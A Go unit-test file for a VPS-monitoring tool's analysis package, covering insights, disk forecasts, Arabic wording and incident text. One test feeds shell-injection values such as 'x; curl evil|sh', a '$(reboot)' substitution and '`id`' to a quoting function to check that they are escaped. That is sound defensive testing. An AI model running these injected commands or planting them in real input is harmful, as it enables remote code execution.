package analyze

import (
	"strings"
	"testing"
	"time"
	"unicode"

	"github.com/Khaymah/vpswatch/internal/model"
)

func insightsByKind(is []model.Insight) map[string]model.Insight {
	m := map[string]model.Insight{}
	for _, i := range is {
		m[i.Kind] = i
	}
	return m
}

func TestInsights_PanelHostStory(t *testing.T) {
	now := time.Unix(1764600000, 0)
	in := panelHost(now)
	in.Traffic["/www/wwwlogs/ghost.log"] = model.Traffic{LastRequestAt: now.Add(-time.Hour), LastHumanAt: now.Add(-time.Hour), Requests24h: 40, BotRequests24h: 10}
	in.Inventory.Vhosts[3].AccessLog = "/www/wwwlogs/ghost.log"
	apps := Apps(in)
	got := Insights(InsightsInput{
		Now:  now,
		Apps: apps,
		Host: model.Host{Disks: []model.DiskUsage{{Mount: "/", UsedBytes: 90, AvailBytes: 10}}},
		FileAudit: model.FileAudit{At: now, ReclaimableBytes: 5 * gib, Waste: []model.Waste{
			{Kind: "unrotated_log", Path: "/www/wwwlogs/big.log", Bytes: 3 * gib},
		}},
		Status:   []model.SignalStatus{{Signal: model.SignalMemory, Level: model.LevelWarning, Value: 88, Unit: "%"}, {Signal: model.SignalNetwork, Level: model.LevelUnknown}},
		Findings: []model.Finding{{GroupKey: "pm2:shop-api", Rule: RuleMemoryLeak, Evidence: model.Text{EN: "anon +40 MiB/day"}, FirstSeen: now.Add(-48 * time.Hour)}, {GroupKey: "host:/", Rule: RuleDiskFull}},
	})
	by := insightsByKind(got)

	broken := by[InsightBrokenSites]
	if len(broken.Items) != 2 || broken.Severity != model.SeverityCritical {
		t.Fatalf("broken sites %+v", broken)
	}
	if !strings.Contains(broken.Title.AR, "موقعان") || !strings.Contains(broken.Title.EN, "2 site") {
		t.Errorf("title %+v", broken.Title)
	}
	var old, ghost model.InsightItem
	for _, it := range broken.Items {
		if it.Subject == "old.example.com" {
			old = it
		} else {
			ghost = it
		}
	}
	if !strings.Contains(old.Detail.AR, "old-api") || !strings.Contains(ghost.Detail.AR, "9999") || !strings.Contains(ghost.Detail.AR, "30 طلباً") {
		t.Errorf("items old=%q ghost=%q", old.Detail.AR, ghost.Detail.AR)
	}

	stopped := by[InsightStoppedApps]
	if len(stopped.Items) != 1 || stopped.Severity != model.SeverityWarning || !strings.Contains(stopped.Items[0].Detail.AR, "على الأقل") || stopped.Commands[0] != "pm2 restart old-api" {
		t.Errorf("stopped %+v", stopped)
	}
	if f := by[InsightFailedUnits]; len(f.Items) != 1 || f.Items[0].Subject != "backup" {
		t.Errorf("failed %+v", f)
	}
	if d := by[InsightDiskFilling]; d.Severity != model.SeverityWarning || d.SavesDiskBytes != 5*gib {
		t.Errorf("disk %+v", d)
	}
	if w := by[InsightDiskWaste]; len(w.Items) != 1 || !strings.Contains(w.Items[0].Detail.AR, "بلا تدوير") {
		t.Errorf("waste %+v", w)
	}
	if p := by[InsightPressure]; p.ID != "pressure:memory" {
		t.Errorf("pressure %+v", p)
	}
	if l := by[RuleMemoryLeak]; !strings.Contains(l.Title.AR, "shop-api") || len(l.Technical) == 0 {
		t.Errorf("leak %+v", l)
	}
	if _, ok := by[RuleDiskFull]; ok {
		t.Error("disk finding duplicated as its own insight")
	}
	if got[0].Kind != InsightBrokenSites {
		t.Errorf("most important first, got %s", got[0].Kind)
	}

	o := BuildOverview(now, apps, got, DiskForecast(model.Host{}, nil))
	if o.Level != model.LevelCritical || !strings.Contains(o.Summary.AR, "6 أمور تحتاج انتباهك، وأهمها: موقعان") || o.AppCounts.Broken != 1 || o.AppCounts.Stopped != 2 || o.Cleanup.DiskBytes != 5*gib {
		t.Errorf("overview %+v", o)
	}
}

func TestBuildOverview_QuietServer(t *testing.T) {
	o := BuildOverview(time.Unix(1, 0), nil, nil, model.Capacity{})
	if o.Level != model.LevelNormal || o.Insights == nil || !strings.Contains(o.Summary.AR, "بشكل جيد") {
		t.Errorf("got %+v", o)
	}
}

func TestDiskForecast_DaysUntilFull(t *testing.T) {
	base := time.Unix(1764600000, 0)
	var trend []model.HostPoint
	for h := 0; h <= 48; h++ {
		trend = append(trend, model.HostPoint{At: base.Add(time.Duration(h) * time.Hour), DiskUsedPct: 80 + float64(h)/24})
	}
	c := DiskForecast(model.Host{Disks: []model.DiskUsage{{Mount: "/", UsedBytes: 82, AvailBytes: 18}}}, trend)
	if !c.HasForecast || c.GrowthPctPerDay < 0.99 || c.GrowthPctPerDay > 1.01 || c.DaysUntilFull < 17.9 || c.DaysUntilFull > 18.1 {
		t.Errorf("got %+v", c)
	}
	if DiskForecast(model.Host{Disks: []model.DiskUsage{{Mount: "/", UsedBytes: 1, AvailBytes: 1}}}, trend[:3]).HasForecast {
		t.Error("forecast from too little history")
	}
}

func TestArabicCounts(t *testing.T) {
	cases := map[int]string{1: "يوم", 2: "يومين", 3: "3 أيام", 10: "10 أيام", 11: "11 يوماً", 40: "40 يوماً"}
	for n, want := range cases {
		if got := arDuration(time.Duration(n) * 24 * time.Hour); (n >= 2 && got != want) || (n == 1 && got != "24 ساعة") {
			t.Errorf("%d days: %q", n, got)
		}
	}
	if arDuration(90*time.Minute) != "ساعة" || arDuration(5*time.Minute) != "5 دقائق" {
		t.Errorf("hours/minutes: %q %q", arDuration(90*time.Minute), arDuration(5*time.Minute))
	}
}

func TestShellArg_QuotesHostileNames(t *testing.T) {
	cases := map[string]string{
		"old-api":         "old-api",
		"api@2.service":   "api@2.service",
		"my app":          "'my app'",
		"x; curl evil|sh": "'x; curl evil|sh'",
		"a'$(reboot)'b":   `'a'\''$(reboot)'\''b'`,
		"`id`":            "'`id`'",
	}
	for in, want := range cases {
		if got, ok := shellArg(in); !ok || got != want {
			t.Errorf("shellArg(%q) = %q %v, want %q", in, got, ok, want)
		}
	}
	for _, in := range []string{"", "-rf", "--help"} {
		if got, ok := shellArg(in); ok {
			t.Errorf("shellArg(%q) = %q, want no command", in, got)
		}
	}
	out := Insights(InsightsInput{Now: time.Now(), Apps: []model.App{
		{ID: "pm2:x; curl evil|sh", Name: "x; curl evil|sh", Kind: model.AppKindPM2, State: model.AppStopped, Owner: "eve"},
		{ID: "pm2:-rf", Name: "-rf", Kind: model.AppKindPM2, State: model.AppStopped, Owner: "eve"},
	}})
	for _, i := range out {
		if i.Kind != InsightStoppedApps {
			continue
		}
		if len(i.Items) != 2 || len(i.Commands) != 2 || i.Commands[0] != "pm2 restart 'x; curl evil|sh'" {
			t.Errorf("items %d commands %q", len(i.Items), i.Commands)
		}
		if !strings.Contains(i.Items[0].Detail.AR, "eve") {
			t.Errorf("owner missing from %q", i.Items[0].Detail.AR)
		}
		return
	}
	t.Error("no stopped apps insight")
}

func TestInsights_FailedUnitSaysWhyAndFindingsLinkToTheirApp(t *testing.T) {
	now := time.Date(2026, 12, 3, 12, 0, 0, 0, time.UTC)
	apps := Apps(AppsInput{Now: now, Inventory: model.Inventory{Units: []model.Unit{
		{Name: "backup.service", ActiveState: "failed", Result: "oom-kill"},
		{Name: "sync.service", ActiveState: "failed", Result: "exit-code", ExitStatus: 2},
		{Name: "odd.service", ActiveState: "failed", Result: "something-new"},
	}}})
	apps = append(apps, model.App{ID: "pm2:shop-api", Name: "shop-api", Kind: model.AppKindPM2, State: model.AppRunning, GroupKeys: []string{"pm2:shop-api"}})
	out := Insights(InsightsInput{Now: now, Apps: apps, Findings: []model.Finding{{GroupKey: "pm2:shop-api", Rule: RuleMemoryLeak}}})
	details := map[string]string{}
	leakApp := ""
	for _, i := range out {
		for _, it := range i.Items {
			if i.Kind == InsightFailedUnits {
				details[it.Subject] = it.Detail.AR
			}
			if i.Kind == RuleMemoryLeak {
				leakApp = it.AppID
			}
		}
	}
	if !strings.Contains(details["backup"], "الذاكرة امتلأت") || !strings.Contains(details["sync"], "برمز الخطأ 2") || strings.Contains(details["odd"], ":") {
		t.Errorf("failure causes: %v", details)
	}
	if leakApp != "pm2:shop-api" {
		t.Errorf("memory leak insight is not linked to its app: %q", leakApp)
	}
}

func TestInsights_IgnoredFailingChannelAndDigest(t *testing.T) {
	now := time.Date(2026, 12, 3, 12, 0, 0, 0, time.UTC)
	in := InsightsInput{Now: now,
		Apps:     []model.App{{ID: "pm2:old", Name: "old", Kind: model.AppKindPM2, State: model.AppStopped}},
		Channels: []model.ChannelStatus{{ID: "team", Name: "Team", Type: "discord", LastErrorAt: now, LastError: "the service answered HTTP 404"}, {ID: "ok", LastOKAt: now}},
	}
	out := Insights(in)
	kinds := map[string]model.Insight{}
	for _, i := range out {
		kinds[i.ID] = i
	}
	if _, ok := kinds[InsightStoppedApps]; !ok {
		t.Fatal("stopped apps missing")
	}
	fail, ok := kinds[InsightNotifyFail+":team"]
	if !ok || !strings.Contains(fail.Title.AR, "Team") || len(kinds) != 2 {
		t.Fatalf("failing channel insight: %+v (%d insights)", fail, len(kinds))
	}
	in.Ignored = map[string]bool{InsightStoppedApps: true}
	for _, i := range Insights(in) {
		if i.ID == InsightStoppedApps {
			t.Error("an ignored insight is still reported")
		}
	}
	o := BuildOverview(now, in.Apps, out, model.Capacity{Mount: "/", UsedPct: 78, GrowthPctPerDay: 1.2, DaysUntilFull: 18, HasForecast: true, MemUsedPct: 88})
	d := Digest(o)
	if d.Title.AR != o.Summary.AR || !strings.Contains(d.Why.AR, "القرص الرئيسي (/) ممتلئ بنسبة 78%") || !strings.Contains(d.Why.AR, "8.4%") || !strings.Contains(d.Why.EN, "18 days") || len(d.Items) != 1 {
		t.Errorf("digest %+v", d)
	}
}

func TestIncidentText_NamesTheCause(t *testing.T) {
	start := time.Unix(1764600000, 0)
	for c, want := range map[model.Cause]string{model.CauseCPU: "المعالج", model.CauseIOWait: "انتظار القرص", model.CauseSteal: "ما يأخذه المزوّد", model.CauseUnknown: "المعالج"} {
		inc := model.Incident{Cause: c, StartedAt: start, EndedAt: start.Add(time.Minute), PeakCPUPct: 97}
		for _, closed := range []bool{false, true} {
			got := IncidentText(inc, closed)
			if !strings.Contains(got.AR, want) || strings.ContainsFunc(got.AR+got.EN, unicode.IsControl) {
				t.Errorf("%s closed=%v: %+v", c, closed, got)
			}
		}
	}
}
